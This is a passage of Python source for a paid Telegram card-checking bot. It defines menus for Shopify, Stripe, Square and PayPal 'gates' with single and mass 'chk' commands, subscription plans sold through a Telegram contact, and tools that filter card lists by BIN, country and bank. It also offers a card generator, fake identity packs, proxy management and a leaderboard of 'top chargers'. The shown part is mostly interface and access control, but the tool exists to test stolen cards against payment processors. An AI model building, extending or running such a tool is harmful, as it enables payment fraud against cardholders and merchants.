    _SB[_ch] = chr(0x1D7EC + _i)
del _i, _ch

def _sb(text: str) -> str:
    return "".join(_SB.get(c, c) for c in str(text))

E_USER    = '<tg-emoji emoji-id="5260399854500191689">👤</tg-emoji>'
E_GEAR    = '<tg-emoji emoji-id="5447611706496808621">⚙️</tg-emoji>'
E_TOOLS   = '<tg-emoji emoji-id="5445347129155419150">⚙️</tg-emoji>'
E_ROCKET  = '<tg-emoji emoji-id="5373346752671804066">🚀</tg-emoji>'
E_CROWN   = '<tg-emoji emoji-id="5249273776079640466">👑</tg-emoji>'
E_BACK    = '<tg-emoji emoji-id="5445408306669582934">↩️</tg-emoji>'
E_EXIT    = '<tg-emoji emoji-id="4915853119839011973">🚪</tg-emoji>'
E_SHIELD  = '<tg-emoji emoji-id="5134452506935427991">🛡</tg-emoji>'
E_DOT_OFF = '<tg-emoji emoji-id="5260342697075416641">🔴</tg-emoji>'
E_DRAGON  = '<tg-emoji emoji-id="4904742417401381633">🐉</tg-emoji>'
E_MOUSE   = '<tg-emoji emoji-id="4916105371858240403">🖱️</tg-emoji>'
E_CHECK   = '<tg-emoji emoji-id="4915791289489818259">✅</tg-emoji>'
E_HEART   = '<tg-emoji emoji-id="5411294854611223115">❤️‍🩹</tg-emoji>'
E_DIAMOND = '<tg-emoji emoji-id="5280962371207077415">💎</tg-emoji>'
E_GATES_D = '<tg-emoji emoji-id="5767209624675553166">💎</tg-emoji>'
E_RESP_D  = '<tg-emoji emoji-id="5771593652413406290">💎</tg-emoji>'
E_RESP_INSUFF = '<tg-emoji emoji-id="5769454896138949400">💎</tg-emoji>'

# Mass-result file titles (ids supplied by the owner).
E_MSH_FULL    = '<tg-emoji emoji-id="5891216553260617496">💎</tg-emoji>'
E_MSH_CHARGED = '<tg-emoji emoji-id="5890886540858494906">💎</tg-emoji>'
E_SPEED   = '<tg-emoji emoji-id="5085022089103016925">⚡️</tg-emoji>'
E_STAR_S  = '<tg-emoji emoji-id="5267500801240092311">⭐</tg-emoji>'
E_LIGHTNING = '<tg-emoji emoji-id="5323761960829862762">⚡️</tg-emoji>'
E_FIRE    = '<tg-emoji emoji-id="5222148368955877900">🔥</tg-emoji>'
E_DEVIL   = '<tg-emoji emoji-id="5956458296192802006">😈</tg-emoji>'
E_GATES_FIRE = '<tg-emoji emoji-id="5319304613705298647">🔥</tg-emoji>'
E_GATE_AUTH  = '<tg-emoji emoji-id="5116553153419936517">😇</tg-emoji>'
E_GATE_SHOPIFY = '<tg-emoji emoji-id="5172632227871196306">🌟</tg-emoji>'

def ui_head(title: str, emoji: str = "") -> str:
    """Page header: bold title, optional icon, heavy rule."""
    title = _sb(title)
    return f'<b>{title}</b> {emoji}\n{SEP}' if emoji else f'<b>{title}</b>\n{SEP}'

def ui_section(title: str, emoji: str = "") -> str:
    """Block title inside a page."""
    title = _sb(title)
    return f'{emoji} <b>{title}</b>' if emoji else f'<b>{title}</b>'

def ui_kv(label: str, value, mono: bool = True, emoji: str = "") -> str:
    """One row. Mono by default — this is where cards, BINs and ids belong."""
    val = f'<code>{html.escape(str(value))}</code>' if mono else str(value)
    pre = f'{emoji} ' if emoji else ''
    return f'{pre}<b>{_sb(label)}</b>{TAB}{val}'

def ui_cmd(cmd: str, desc: str) -> str:
    """Command row: mono command, plain description."""
    return f'<code>{cmd}</code>{TAB}{desc}'

def ui_note(text: str) -> str:
    # Plain text on purpose: the UI does not use italics anywhere.
    return str(text)

_NO_PLAN_MSG = (
    f"{ui_head('𝗔𝗰𝗰𝗲𝘀𝘀 𝗗𝗲𝗻𝗶𝗲𝗱', E_ALERT)}\n\n"
    f'<b>You do not have an active plan buy a plan from bot or contact '
    f'<a href="https://t.me/dotjsx">@dotjsx</a> {E_SKULL}</b>'
)

# ── Free mode (/free on|off, owner-only) ──────────────────────────────────
# DB-backed (bot_settings, same as admins/sys_proxies) so it survives a dyno
# restart/redeploy — unlike the settings.json-backed bot_enabled toggle.
# When on, every plan/gate check below passes for everyone.
def _free_mode() -> bool:
    try:
        return db_get_setting("free_mode") == "1"
    except Exception:
        return False

async def _require_plan(message: types.Message) -> bool:
    if await asyncio.to_thread(_free_mode):
        return True
    uid = message.from_user.id
    if await _is_staff(uid):
        return True
    pdata = await asyncio.to_thread(get_premium, uid)
    if pdata and pdata.get("expiry", 0) > time.time():
        return True
    await message.reply(_NO_PLAN_MSG, parse_mode="HTML")
    return False

# ── Admins (staff the owner grants) ─────────────────────────────────────────
# A JSON id list in bot_settings (30s TTL cached, same as sys_proxies). Admins
# may run the key/plan/user commands; the bot toggle, broadcast, proxies,
# export/import, plan editor and shop approvals stay owner-only.
def _get_admins() -> list[int]:
    try:
        raw = db_get_setting("admins")
    except Exception:
        return []
    if not raw:
        return []
    try:
        return [int(x) for x in json.loads(raw)]
    except (json.JSONDecodeError, TypeError, ValueError):
        return []

def _set_admins(ids: list[int]):
    db_set_setting("admins", json.dumps(ids))

async def _is_staff(uid: int) -> bool:
    return _is_owner(uid) or uid in await asyncio.to_thread(_get_admins)

# ── Per-plan gate toggles ───────────────────────────────────────────────────
# Central registry of toggleable gates (key → display label). Plans store a
# JSON `gates` dict; a missing key means enabled. Adding a new gate = one entry
# here + one `_gate_allowed(...)` call in its handler.
_GATES = {
    "sh":  "𝗦𝗵𝗼𝗽𝗶𝗳𝘆",
    "msh": "𝗠𝗮𝘀𝘀 𝗦𝗵𝗼𝗽𝗶𝗳𝘆",
    "st":  "𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵",
    "mst": "𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵",
    "co":  "𝗦𝘁𝗿𝗶𝗽𝗲 𝗖𝗢",
}

async def _gate_allowed(message: types.Message, gate: str) -> bool:
    """Check whether the user's plan has `gate` enabled; reply + False if not.

    Fails open on missing/legacy data so old plans and DB hiccups never lock
    paying users out. Staff always allowed (mirrors _require_plan).
    """
    if await asyncio.to_thread(_free_mode):
        return True
    uid = message.from_user.id
    if await _is_staff(uid):
        return True
    pdata = await asyncio.to_thread(get_premium, uid)
    if not pdata:
        return True  # _require_plan already handles the no-plan case
    plan_key = pdata.get("plan_key")
    if not plan_key:
        return True  # legacy record without plan_key — allow all
    plan = await asyncio.to_thread(get_plan, plan_key)
    if not plan:
        return True
    if (plan.get("gates") or {}).get(gate, True):
        return True
    plan_name = html.escape(str(pdata.get("plan") or plan.get("name") or "𝗬𝗼𝘂𝗿 𝗣𝗹𝗮𝗻"))
    await message.reply(
        f"{ui_head('𝗚𝗔𝗧𝗘 𝗟𝗢𝗖𝗞𝗘𝗗', E_CAPTCHA)}\n\n"
        f"{ui_note('This gate requires a higher plan than')} <b>{plan_name}</b>\n"
        f"{ui_note('Upgrade from')} <a href=\"https://t.me/dotjsx\">@dotjsx</a>",
        parse_mode="HTML",
    )
    return False

COUNTRY_FLAG_EMOJI_IDS = {
    "🇦🇨": "5195460876697635325", "🇦🇩": "5195013852206499725",
    "🇦🇪": "5197308485729030728", "🇦🇫": "5195062505596028018",
    "🏳": "5195231834681673179", "🇦🇬": "5197708153910758014",
    "🇦🇮": "5197409877021984812", "🇦🇱": "5195208229541413769",
    "🇦🇲": "5195310157705283727", "🇦🇴": "5195172156111095420",
    "🇦🇶": "5195260366149419186", "🇦🇷": "5197614867221087299",
    "🇦🇸": "5195044715841489171", "🇦🇹": "5197425450573402357",
    "🇦🇺": "5195232272768339588", "🇦🇼": "5197188020486313204",
    "🇦🇽": "5195232272768339587", "🇦🇿": "5195179556339747743",
    "🇧🇦": "5195078955320773137", "🇧🇧": "5195464072153304501",
    "🇧🇩": "5197350563523627799", "🇧🇪": "5195322784909134010",
    "🇧🇫": "5195144853003994206", "🇧🇬": "5195432813381321979",
    "🇧🇭": "5195447558004048541", "🇧🇮": "5195231826091738884",
    "🇧🇯": "5195283610512424823", "🇧🇱": "5197262598298436471",
    "🇧🇲": "5197180401214329283", "🇧🇳": "5195324614565201048",
    "🇧🇴": "5195286101593460436", "🇧🇶": "5197618401979172760",
    "🇧🇷": "5195172465348739235", "🇧🇸": "5197464620675138373",
    "🇧🇹": "5197162607164819300", "🇧🇻": "5195444134915115933",
    "🇧🇼": "5195230056565212258", "🇧🇾": "5197648075908218234",
    "🇧🇿": "5197470655104189125", "🇨🇦": "5195072731913161138",
    "🇨🇨": "5197586279918765502", "🇨🇩": "5197475091805408230",
    "🇨🇫": "5197205350679350409", "🇨🇬": "5197454952703754441",
    "🇨🇭": "5195415470303382714", "🇨🇮": "5195257071909505308",
    "🇨🇰": "5195233458179315545", "🇨🇱": "5194935662326877378",
    "🇨🇲": "5195165636350740083", "🇨🇳": "5195237641477459275",
    "🇨🇴": "5197336334296977844", "🇨🇵": "5194923443144919522",
    "🇨🇷": "5197164870612583978", "🇨🇺": "5197353561410800395",
    "🇨🇻": "5195001315196962775", "🇨🇼": "5195175458940944453",
    "🇨🇽": "5197257865244475855", "🇨🇾": "5195413206855615718",
    "🇨🇿": "5197584780975178286", "🇩🇪": "5194979964914534038",
    "🇩🇬": "5197349485486833392", "🇩🇯": "5197348291485929591",
    "🇩🇰": "5197373112101930300", "🇩🇲": "5197649686520956010",
    "🇩🇴": "5194906280455604706", "🇩🇿": "5197194875254113930",
    "🇪🇦": "5195081970387815916", "🇪🇨": "5194914440893469722",
    "🇪🇪": "5197504134374268925", "🇪🇬": "5195089039903988470",
    "🇪🇭": "5197555437758611504", "🇪🇷": "5197658289340452827",
    "🇪🇸": "5194925556268826012", "🇪🇹": "5197604898601992073",
    "🇪🇺": "5194962956844042606", "🇫🇮": "5197619535850537760",
    "🇫🇯": "5197212772382836119", "🇫🇰": "5195461031316459205",
    "🇫🇲": "5195034562538802297", "🇫🇴": "5197231988066520741",
    "🇫🇷": "5197436965380720614", "🇬🇦": "5197650304996250315",
    "🇬🇧": "5195387303907855292", "🇬🇩": "5197563598196473667",
    "🇬🇪": "5195310406813388746", "🇬🇫": "5195348528943108587",
    "🇬🇬": "5197360227200042969", "🇬🇭": "5197446684891711227",
    "🇬🇮": "5195362942853352532", "🇬🇱": "5197555283139791630",
    "🇬🇲": "5197628838749702635", "🇬🇳": "5195434780476344356",
    "🇬🇵": "5197697502391863864", "🇬🇶": "5197435943178504837",
    "🇬🇷": "5195058726024808656", "🇬🇸": "5195240020889338323",
    "🇬🇹": "5197484308805224036", "🇬🇺": "5197417668092662196",
    "🇬🇼": "5197660763241611147", "🇬🇾": "5197311384831954421",
    "🇭🇰": "5197655995827915555", "🇹🇼": "5195237641477459275",
    "🇭🇲": "5197261262563608808", "🇭🇳": "5197560222352179774",
    "🇭🇷": "5197532700201750032", "🇭🇹": "5197158728809350709",
    "🇭🇺": "5195069712551150491", "🇮🇨": "5197670791990248416",
    "🇮🇩": "5197396768781797308", "🇮🇪": "5194984234112026140",
    "🇮🇱": "5197500032680495933", "🇮🇲": "5197325665598212409",
    "🇮🇳": "5197491966731915895", "🇮🇴": "5195282502410862746",
    "🇮🇶": "5195179586404515327", "🇮🇷": "5195226444497719213",
    "🇮🇸": "5195186527071669031", "🇮🇹": "5194906392124755017",
    "🇯🇪": "5195093210317227298", "🇯🇲": "5197436797876994367",
    "🇯🇴": "5195130297359829518", "🇯🇵": "5195239273565033604",
    "🇰🇪": "5197592705189840818", "🇰🇬": "5195416913412394618",
    "🇰🇭": "5197259428612572336", "🇰🇮": "5197420111929053767",
    "🇰🇲": "5195079311803058275", "🇰🇳": "5195391293932473700",
    "🇰🇵": "5195365884905948773", "🇰🇷": "5195386608123151612",
    "🇰🇼": "5197452938364098269", "🇰🇾": "5197603021701282458",
    "🇰🇿": "5197550240848182536", "🇱🇦": "5195214916805491998",
    "🇱🇧": "5355034395101138554", "🇱🇨": "5197334775223845569",
    "🇱🇮": "5195129150603559090", "🇱🇰": "5197339912004732425",
    "🇱🇷": "5197453801652520992", "🇱🇸": "5197270226160357120",
    "🇱🇹": "5197199329135200917", "🇱🇺": "5197582633491534026",
    "🇱🇻": "5197660776126513741", "🇱🇾": "5195402624056200448",
    "🇲🇦": "5195216836655877724", "🇲🇨": "5195095246131728067",
    "🇲🇩": "5195333298989075133", "🇲🇪": "5197479953708384464",
    "🇲🇫": "5197568932545859283", "🇲🇬": "5197368542256730217",
    "🇲🇭": "5197411182692042902", "🇲🇰": "5194971456584321806",
    "🇲🇱": "5197345014425879205", "🇲🇲": "5195307808358172820",
    "🇲🇳": "5197200458711597945", "🇲🇴": "5195237641477459275",
    "🇲🇵": "5194924379447789298", "🇲🇶": "5197182845050719832",
    "🇲🇷": "5195267057708467510", "🇲🇸": "5197640718629244415",
    "🇲🇹": "5197160610005028109", "🇲🇺": "5197202541770738850",
    "🇲🇻": "5195222231134800010", "🇲🇼": "5195449499329267725",
    "🇲🇽": "5195114182642535134", "🇲🇾": "5195342571823466817",
    "🇲🇿": "5197636737194558962", "🇳🇦": "5195256981715190336",
    "🇳🇨": "5197166884952245360", "🇳🇪": "5195425486167113936",
    "🇳🇫": "5195048430988200281", "🇳🇬": "5197636720014690916",
    "🇳🇮": "5197231644469136958", "🇳🇱": "5197565079960192539",
    "🇳🇴": "5197195966175808470", "🇳🇵": "5195460060653847851",
    "🇳🇷": "5197624363393777607", "🇳🇺": "5197241475649274766",
    "🇳🇿": "5195050913479295286", "🇴🇲": "5197642617004789140",
    "🇵🇦": "5197540121905234892", "🇵🇪": "5197207034306527156",
    "🇵🇫": "5197535599304674597", "🇵🇬": "5194926694435161746",
    "🇵🇭": "5197321267551704215", "🇵🇰": "5194968729280088874",
    "🇵🇱": "5195264802850636770", "🇵🇲": "5197208773768284995",
    "🇵🇳": "5195256419074477533", "🇵🇷": "5197222513368666212",
    "🇵🇸": "5195231834681673179", "🇵🇹": "5195180514117454940",
    "🇵🇼": "5194985204774638769", "🇵🇾": "5195339427907404762",
    "🇶🇦": "5197155421684532609", "🇷🇪": "5197644094473535043",
    "🇺🇸": "5474446335744680905",
}

# BIN APIs disagree on the country field: binlist returns a flag emoji, handyapi
# returns a 2-letter code inside `emoji`, antipublic returns ALL-CAPS names, and
# some records only carry `country_code`. Normalise once so /sh, /msh and /bin
# all render "United States 🇺🇸" (with the custom emoji when we know its id).
_COUNTRY_CODE_NAMES = {
    "US": "United States", "GB": "United Kingdom", "CA": "Canada",
    "AU": "Australia", "NZ": "New Zealand", "IE": "Ireland",
    "DE": "Germany", "FR": "France", "IT": "Italy", "ES": "Spain",
    "PT": "Portugal", "NL": "Netherlands", "BE": "Belgium",
    "CH": "Switzerland", "AT": "Austria", "SE": "Sweden", "NO": "Norway",
    "DK": "Denmark", "FI": "Finland", "PL": "Poland", "CZ": "Czech Republic",
    "GR": "Greece", "HU": "Hungary", "RO": "Romania", "BG": "Bulgaria",
    "UA": "Ukraine", "RU": "Russia", "TR": "Turkey", "IL": "Israel",
    "AE": "United Arab Emirates", "SA": "Saudi Arabia", "QA": "Qatar",
    "KW": "Kuwait", "ZA": "South Africa", "NG": "Nigeria", "EG": "Egypt",
    "MA": "Morocco", "KE": "Kenya", "BR": "Brazil", "MX": "Mexico",
    "AR": "Argentina", "CL": "Chile", "CO": "Colombia", "PE": "Peru",
    "IN": "India", "PK": "Pakistan", "BD": "Bangladesh", "ID": "Indonesia",
    "MY": "Malaysia", "SG": "Singapore", "PH": "Philippines",
    "TH": "Thailand", "VN": "Vietnam", "JP": "Japan", "KR": "South Korea",
    "CN": "China", "HK": "Hong Kong", "TW": "Taiwan",
}

def _iso_to_flag(code: str) -> str:
    code = re.sub(r"[^A-Za-z]", "", str(code or "")).upper()
    if len(code) != 2:
        return ""
    return "".join(chr(0x1F1E6 + ord(ch) - ord("A")) for ch in code)

def _country_name(raw) -> str:
    name = str(raw or "").strip()
    if not name or name.lower() == "unknown":
        return "Unknown"
    raw_code = re.sub(r"[^A-Za-z]", "", name).upper()
    if len(raw_code) == 2 and (name.isupper() or name.islower()):
        mapped = _COUNTRY_CODE_NAMES.get(raw_code)
        if mapped:
            return mapped
    name = _clean_country_name(name)
    # "POLAND" -> "Poland"; leave real mixed case ("United States") alone.
    if name.isupper() or name.islower():
        name = name.title()
    return name

def _flag_emoji(bi: dict) -> str:
    """Return the flag emoji for a bin_info dict, '' when unknown."""
    flag = str(bi.get("emoji") or "").strip()
    if len(flag) == 2 and flag.isalpha():
        flag = _iso_to_flag(flag)
    if not flag:
        flag = _iso_to_flag(str(bi.get("country_code") or ""))
    return flag

def _country_flag_html(bi: dict) -> str:
    """Custom-emoji flag for an HTML message, plain emoji as fallback."""
    flag = _flag_emoji(bi)
    if not flag:
        return ""
    fid = COUNTRY_FLAG_EMOJI_IDS.get(flag)
    if fid:
        return f' <tg-emoji emoji-id="{fid}">{flag}</tg-emoji>'
    return f" {flag}"

def _country_line(bi: dict) -> str:
    """'United States 🇺🇸' — plain text (file rows, logs, stealer text)."""
    flag = _flag_emoji(bi)
    return f"{_country_name(bi.get('country', 'Unknown'))} {flag}".strip()

_BOT_DIR = os.path.dirname(os.path.abspath(__file__))

class ShopStates(StatesGroup):
    entering_txid = State()

class PlanEditStates(StatesGroup):
    waiting_field_value = State()
    waiting_add_line = State()

class ExpStates(StatesGroup):
    waiting_qty = State()

PE = "planedit:"

# ── Welcome & Menu Text ───────────────────────────────────────────────────────

BOT_VERSION = "1.0"

# Shorter rule used inside the welcome card (the page SEP is one step heavier).
WSEP = "━━━━━━━━━━━━━━━━━"

def _build_welcome_text(first_name: str, user_id: int, username: str | None = None) -> str:
    # Username link when the user has one, profile link otherwise — the visible
    # text stays the first name either way.
    if username:
        user_link = f'<a href="https://t.me/{html.escape(username)}">{html.escape(first_name)}</a>'
    else:
        user_link = f'<a href="tg://user?id={user_id}">{html.escape(first_name)}</a>'
    dev_link = '<a href="https://t.me/dotjsx">𝙅𝙎𝙊𝙉</a>'
    body = (
        f"𝗪𝗲𝗹𝗰𝗼𝗺𝗲 {user_link} 𝘁𝗼 𝗝𝘀𝗼𝗻 𝗰𝗵𝗸 {E_DRAGON}\n\n"
        f"<code>This bot promises you fast and safe checkups with different gateways and perfect tools for your use!</code>\n\n"
        f"𝗩𝗲𝗿𝘀𝗶𝗼𝗻 - <code>{BOT_VERSION}</code> {E_FIRE}\n\n"
        f"朱 𝗕𝗼𝘁 𝗗𝗲𝘃 - {dev_link} {E_DEVIL}"
    )
    # The whole card is one bold block; links, code and custom emoji nest fine.
    return f"<b>{body}</b>"

def _tools_menu_text() -> str:
    return ui_head("Gates", E_GATES_FIRE)


def _gates_menu_buttons(show_square: bool = False) -> dict:
    top = [
        {
            "text": "Auth",
            "callback_data": "gates:auth",
            "style": "primary",
        },
        {
            "text": "Charge",
            "callback_data": "gates:charge",
            "style": "primary",
        },
    ]
    if show_square:
        top.append({
            "text": "Square",
            "callback_data": "gates:sq",
            "style": "primary",
        })
        top.append({
            "text": "PayPal",
            "callback_data": "gates:pp",
            "style": "primary",
        })
    return {"inline_keyboard": [
        top,
        [{
            "text": "𝗕𝗮𝗰𝗸",
            "callback_data": "joined_back",
            "style": "success",
            "icon_custom_emoji_id": "5445408306669582934",
        }],
    ]}


def _gates_sub_back_buttons() -> dict:
    return {"inline_keyboard": [[{
        "text": "𝗕𝗮𝗰𝗸",
        "callback_data": "joined_tools",
        "style": "success",
        "icon_custom_emoji_id": "5445408306669582934",
    }]]}


def _gates_auth_text() -> str:
    return (
        f'{ui_head("Stripe Auth", E_GATE_AUTH)}\n\n'
        f'<code>/st</code> - <b>𝗦𝗶𝗻𝗴𝗹𝗲 𝗰𝗵𝗸</b>\n'
        f'<code>/mst</code> - <b>𝗠𝗮𝘀𝘀 𝗰𝗵𝗸</b>'
    )


def _gates_charge_text() -> str:
    return (
        f'{ui_head("Shopify", E_GATE_SHOPIFY)}\n\n'
        f'<code>/sh</code> - <b>𝗦𝗶𝗻𝗴𝗹𝗲 𝗰𝗵𝗸</b>\n'
        f'<code>/msh</code> - <b>𝗠𝗮𝘀𝘀 𝗰𝗵𝗸</b>'
    )


def _gates_square_text() -> str:
    return (
        f'{ui_head("Square", E_GATE)}\n\n'
        f'<code>/sq</code> - <b>𝗦𝗶𝗻𝗴𝗹𝗲 𝗰𝗵𝗸</b>\n'
        f'<code>/msq</code> - <b>𝗠𝗮𝘀𝘀 𝗰𝗵𝗸</b>'
    )


def _gates_pp_text() -> str:
    return (
        f'{ui_head("PayPal", E_GATE)}\n\n'
        f'<code>/pp</code> - <b>𝗦𝗶𝗻𝗴𝗹𝗲 𝗰𝗵𝗸</b>\n'
        f'<code>/mpp</code> - <b>𝗠𝗮𝘀𝘀 𝗰𝗵𝗸</b>'
    )

def _tools_cmds_text() -> str:
    # Commands live on the Tools page directly; the old Cmds sub-menu only added
    # a click without adding information.
    def _row(cmd: str, desc: str, bold: bool = True) -> str:
        label = f"<b>{desc}</b>" if bold else desc
        return f'<code>{cmd}</code>  : {label}'

    return (
        f'{ui_head("𝗧𝗼𝗼𝗹𝘀", E_TOOLS)}\n\n'
        f'<b>{_sb("Proxy")}</b> {E_SPARK}\n'
        f'{_row("/proxy", "Manage proxies")}\n'
        f'{_row("/setproxy host:port[:user:pass] or URL", "Add proxy", bold=False)}\n'
        f'{_row("/chkproxy", "Check + remove dead", bold=False)}\n'
        f'{_row("/rmproxy host:port", "Remove proxy", bold=False)}\n'
        f'{_row("/rmproxy all", "Remove all", bold=False)}\n\n'
        f'<b>{_sb("Leaderboard")}</b> {E_MEDAL}\n'
        f'{_row("/top", "Top chargers", bold=False)}\n\n'
        f'<b>{_sb("Cleaner")}</b> {E_UP}\n'
        f'{_row("/clean", "Remove expired + dupes")}\n'
        f'{_row("/split N", "Split file into N parts")}\n'
        f'{_row("/fbin 515462", "Filter by BIN")}\n'
        f'{_row("/fco US", "Filter by country")}\n'
        f'{_row("/fbank Chase", "Filter by bank")}\n'
        f'{_row("/feu", "Exclude EU cards")}\n\n'
        f'<b>{_sb("Account & Extras")}</b> {E_STAR}\n'
        f'{_row("/info", "Account overview")}\n'
        f'{_row("/id", "Show Telegram ID")}\n'
        f'{_row("/gen BIN", "Generate cards")}\n'
        f'{_row("/genx scheme [qty]", "Random BINs by scheme")}\n'
        f'{_row("/rand US", "Random identity")}\n'
        f'{_row("/randplus US", "Full identity pack")}\n'
        f'{_row("/fakemail", "Temporary mailbox")}'
    )

# ── Inline Keyboards (raw dict — supports icon_custom_emoji_id) ──────────────

def _build_joined_menu_buttons(uid: int = 0) -> dict:
    rows = [
        [
            {
                "text": "𝗚𝗮𝘁𝗲𝘀",
                "callback_data": "joined_tools",
                "style": "primary",
                "icon_custom_emoji_id": "5411294854611223115",
            },
            {
                "text": "𝗧𝗼𝗼𝗹𝘀",
                "callback_data": "joined_tools_menu",
                "style": "primary",
                "icon_custom_emoji_id": "5445347129155419150",
            },
        ],
        [
            {
                "text": "𝗣𝗿𝗼𝗳𝗶𝗹𝗲",
                "callback_data": "joined_account",
                "icon_custom_emoji_id": "5260399854500191689",
            },
        ],
    ]
    if _is_owner(uid):
        rows.insert(1, [
            {
                "text": "𝗢𝘄𝗻𝗲𝗿",
                "callback_data": "owner_panel",
                "style": "success",
                "icon_custom_emoji_id": "5249273776079640466",
            },
        ])
    elif uid in _get_admins():
        rows.insert(1, [
            {
                "text": "𝗔𝗱𝗺𝗶𝗻",
                "callback_data": "admin_panel",
                "style": "success",
                "icon_custom_emoji_id": "5249273776079640466",
            },
        ])
    return {"inline_keyboard": rows}

back_button = {
    "inline_keyboard": [
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "style": "success",
                "icon_custom_emoji_id": "5445408306669582934",
            }
        ]
    ]
}


# ── Join Verification ─────────────────────────────────────────────────────────

_join_guard = JoinGuard(ALLOWED_GROUP, REQUIRED_CHANNEL)
_JOIN_CACHE_TTL = _join_guard.cache_ttl
_JOIN_NEGATIVE_CACHE_TTL = _join_guard.negative_cache_ttl
_JOIN_CHECK_CONCURRENCY = _join_guard.concurrency

async def _user_joined_group_and_channel(bot, uid: int) -> bool:
    return await _join_guard.is_joined(bot, uid)

class JoinGuardMiddleware(BaseMiddleware):
    async def on_pre_process_message(self, message: types.Message, data: dict):
        if not message or not message.from_user:
            return
        uid = message.from_user.id

        # Remember every user that sends the bot a message (any chat type) so
        # /broad can reach plan and no-plan users alike. Fire-and-forget.
        asyncio.ensure_future(asyncio.to_thread(
            track_user, uid, message.from_user.username or ""
        ))

        if _is_owner(uid):
            return

        if message.chat.type != "private":
            return

        joined = await _user_joined_group_and_channel(message.bot, uid)
        if joined:
            return

        join_verify_button = {"inline_keyboard": [
            [{
                "text": "𝗝𝗼𝗶𝗻 𝗚𝗿𝗼𝘂𝗽",
                "url": GROUP_JOIN_LINK,
                "icon_custom_emoji_id": "5445163772706582819",
                "style": "primary",
            }],
            [{
                "text": "𝗝𝗼𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹",
                "url": CHANNEL_JOIN_LINK,
                "icon_custom_emoji_id": "5445163772706582819",
                "style": "primary",
            }],
            [{
                "text": "𝗩𝗲𝗿𝗶𝗳𝘆 𝗝𝗼𝗶𝗻",
                "callback_data": "verify_join",
                "icon_custom_emoji_id": "5445408306669582934",
                "style": "success",
            }],
        ]}

        await message.answer(
            f"{ui_head('𝗔𝗖𝗖𝗘𝗦𝗦 𝗗𝗘𝗡𝗜𝗘𝗗', E_FAIL)}\n\n"
            f"{ui_note('Join the group and the channel before using the bot')}\n\n"
            f"{ui_kv('𝗝𝗼𝗶𝗻', 'group &amp; channel', mono=False, emoji=E_BOLT)}\n"
            f"{ui_kv('𝗧𝗵𝗲𝗻', 'press verify', mono=False, emoji=E_OK)}",
            parse_mode="HTML",
            reply_markup=join_verify_button,
        )
        raise CancelHandler()

    async def on_pre_process_callback_query(self, callback_query: types.CallbackQuery, data: dict):
        if not callback_query.from_user:
            return
        uid = callback_query.from_user.id

        if _is_owner(uid):
            return

        cq_data = callback_query.data or ""
        if cq_data == "verify_join":
            return

        msg = callback_query.message
        if not msg or not msg.chat or msg.chat.type != "private":
            return

        joined = await _user_joined_group_and_channel(callback_query.bot, uid)
        if joined:
            return

        await callback_query.answer("𝗝𝗼𝗶𝗻 𝗴𝗿𝗼𝘂𝗽 + 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗳𝗶𝗿𝘀𝘁 ❌", show_alert=True)
        raise CancelHandler()

_PERF_LAT: deque = deque(maxlen=1000)
_PERF_LAG: deque = deque(maxlen=1000)
_PERF_UPDATES = 0


def _perf_record(kind: str, label: str, elapsed: float, lag: float | None) -> None:
    global _PERF_UPDATES
    _PERF_UPDATES += 1
    _PERF_LAT.append(elapsed)
    if lag is not None:
        _PERF_LAG.append(lag)
    if elapsed >= 2.0:
        logger.warning("Slow %s %.2fs (queue %.1fs): %s",
                       kind, elapsed, lag or 0.0, label[:90])
    if _PERF_UPDATES % 100 == 0 and _PERF_LAT:
        lat = sorted(_PERF_LAT)
        lagv = sorted(_PERF_LAG)

        def pct(vals, p):
            return vals[min(len(vals) - 1, int(len(vals) * p))]

        logger.info(
            "Latency n=%d p50=%.2fs p95=%.2fs max=%.2fs | queue p50=%.1fs p95=%.1fs",
            _PERF_UPDATES, pct(lat, 0.5), pct(lat, 0.95), lat[-1],
            pct(lagv, 0.5) if lagv else 0.0,
            pct(lagv, 0.95) if lagv else 0.0,
        )


class TimingMiddleware(BaseMiddleware):
    """Logs handler duration and Telegram queue lag, so "bot feels slow"
    reports come with numbers instead of guesses."""

    @staticmethod
    def _lag(message) -> float | None:
        try:
            return max(0.0, time.time() - message.date.timestamp())
        except Exception:
            return None

    async def on_pre_process_message(self, message, data):
        data["_perf_t0"] = time.perf_counter()
        data["_perf_lag"] = self._lag(message)

    async def on_post_process_message(self, message, results, data):
        t0 = data.get("_perf_t0")
        if t0 is None:
            return
        label = (message.text or message.caption or message.content_type or "?")[:90]
        _perf_record("msg", label, time.perf_counter() - t0, data.get("_perf_lag"))

    async def on_pre_process_callback_query(self, callback_query, data):
        data["_perf_t0"] = time.perf_counter()
        data["_perf_lag"] = (self._lag(callback_query.message)
                             if callback_query.message else None)

    async def on_post_process_callback_query(self, callback_query, results, data):
        t0 = data.get("_perf_t0")
        if t0 is None:
            return
        _perf_record("cb", (callback_query.data or "?")[:90],
                     time.perf_counter() - t0, data.get("_perf_lag"))

async def verify_join_callback(call: types.CallbackQuery):
    uid = call.from_user.id
    joined = await _user_joined_group_and_channel(call.bot, uid)

    if joined:
        await call.answer("𝗩𝗲𝗿𝗶𝗳𝗶𝗲𝗱 ✅", show_alert=True)
        first_name = html.escape(call.from_user.first_name or "User")
        await call.message.edit_text(
            _build_welcome_text(first_name, uid, call.from_user.username),
            parse_mode="HTML",
            reply_markup=_build_joined_menu_buttons(uid),
            disable_web_page_preview=True,
        )
    else:
        await call.answer("𝗝𝗼𝗶𝗻 𝗴𝗿𝗼𝘂𝗽 + 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗳𝗶𝗿𝘀𝘁 ❌", show_alert=True)

# ── Handlers ──────────────────────────────────────────────────────────────────

async def start_handler(message: types.Message):
    uid = message.from_user.id
    first_name = html.escape(message.from_user.first_name or "User")
    await message.reply(
        _build_welcome_text(first_name, uid, message.from_user.username),
        parse_mode="HTML",
        reply_markup=_build_joined_menu_buttons(uid),
        disable_web_page_preview=True,
    )

async def callback_tools(call: types.CallbackQuery):
    await call.answer("𝗚𝗮𝘁𝗲𝘀 ✅", show_alert=False)
    is_staff = await _is_staff(call.from_user.id)
    await call.message.edit_text(
        _tools_menu_text(),
        parse_mode="HTML",
        reply_markup=_gates_menu_buttons(is_staff),
        disable_web_page_preview=True,
    )


async def callback_gates_auth(call: types.CallbackQuery):
    await call.answer("Auth ✅", show_alert=False)
